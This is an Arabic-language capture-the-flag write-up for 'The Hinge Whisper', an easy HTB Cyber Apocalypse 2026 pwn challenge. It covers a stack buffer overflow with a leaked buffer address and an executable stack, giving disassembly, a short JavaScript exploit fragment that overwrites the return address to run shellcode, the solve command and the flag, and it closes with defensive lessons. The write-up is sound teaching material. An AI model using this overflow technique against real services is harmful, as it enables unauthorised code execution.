---
title: "The Hinge Whisper — HTB Cyber Apocalypse 2026 (The Salt Crown)"
author: "Shakir Mahmood"
category: "Pwn"
difficulty: "Easy"
event: "HTB Cyber Apocalypse 2026 — The Salt Crown"
flag: "HTB{th3_h1ng3_wh1sp3r5_t0_th0s3_wh0_l1st3n_268c1992ce84ab60ea0c7e46373f6dc7}"
tags: [pwn, stack, shellcode, elf, nx-disabled]
lang: ar
dir: rtl
---

# The Hinge Whisper

> *هذه الغرفة لا ينبغي أن تكون موجودة. لا يضع أي سجل في Crownspire مكتبة خاصة في هذا الطابق، ولا يفسر أي جدول حراسة الوقت اللازم للوصول إليها، ولهذا تقف Rin فيها الآن. في الجدار البعيد يوجد strongbox قديم بفتحة في وجهه، مختوم كما يختم المرء شيئًا لا يريد فتحه أبدًا.*

**TL;DR** — يسرّب البرنامج عنوان buffer على stack ثم يقرأ كمية بيانات أكبر من حجم ذلك buffer. كما أن ELF يعلّم stack كقابل للتنفيذ. لذلك يصبح الحل مباشرًا: نضع shellcode لـ `/bin/sh` في العنوان المسرّب، نضيف padding حتى saved return address، نكتب RIP بالعنوان المسرّب، ثم نقرأ `flag.txt`.

---

## ١. Recon / first contact

احتوى الأرشيف على ملف ELF واحد 64-bit باسم `the_hinge_whisper`. كشفت strings شكل التفاعل فورًا:

```text
[+] The keyway sits at: %p
[+] Forge your latch-key:
```

كان symbol table موجودًا واحتوى على `service_hatch`، لذلك لم نحتج إلى decompilation كامل لفهم المسار الخطر.

## ٢. الثغرة بلا lore

أظهر disassembly للدالة الصغيرة buffer محليًا حجمه 64-byte، ثم قراءة `0x50` bytes:

```asm
sub rsp, 0x40
lea rax, [rbp-0x40]
mov edx, 0x50
call read
leave
ret
```

إذن الإزاحة إلى saved RIP هي `0x40 + 8 = 72` bytes. كذلك كان program header يحمل `GNU_STACK flags=7`، ما يعني أن NX معطل على stack.

## ٣. Approach & solution — العودة إلى buffer المسرّب

ينتظر exploit تسريب عنوان buffer، ثم يكتب shellcode في بدايته، ويضيف NOP padding حتى 72 bytes، ويستبدل return address بالمؤشر المسرّب.

```js
const payload = Buffer.alloc(72, 0x90);
shellcode.copy(payload, 0);
sock.write(Buffer.concat([payload, p64(leak)]));
sock.write("cat flag.txt; exit\n");
```

لم نحتج إلى ROP chain. أعطانا البرنامج عنوان هبوط موثوقًا وstack قابلًا للتنفيذ.

## ٤. الحصول على العلم

```bash
node solve_hinge_whisper.js 154.57.164.66 32540
```

```
FLAG: HTB{th3_h1ng3_wh1sp3r5_t0_th0s3_wh0_l1st3n_268c1992ce84ab60ea0c7e46373f6dc7}
```

## لماذا يهم ذلك / دروس دفاعية

تسريب مؤشر واحد يمكن أن يفرغ ASLR من قيمته عندما يسمح الهدف أيضًا بالتحكم في control flow. يجب تفعيل NX، والإبقاء على stack canaries، وتجنب طباعة raw addresses، وتقييد `read` بحجم الوجهة الفعلي. حتى في الأدوات الصغيرة، تحول هذه الضوابط الاستغلال من ضربة واحدة إلى مسألة أصعب كثيرًا.

---

> **بقلم شاكر محمود** — HTB وإنستغرام: [@sudoshaker](https://app.hackthebox.com/users/sudoshaker) · GitHub: [drengir1](https://github.com/drengir1) · LinkedIn: [Shakir Mahmoud](https://www.linkedin.com/in/shaker-mahmoud-0726ba305/)

*جزء من سلسلة write-ups كاملة لفعالية HTB Cyber Apocalypse 2026 «The Salt Crown».*
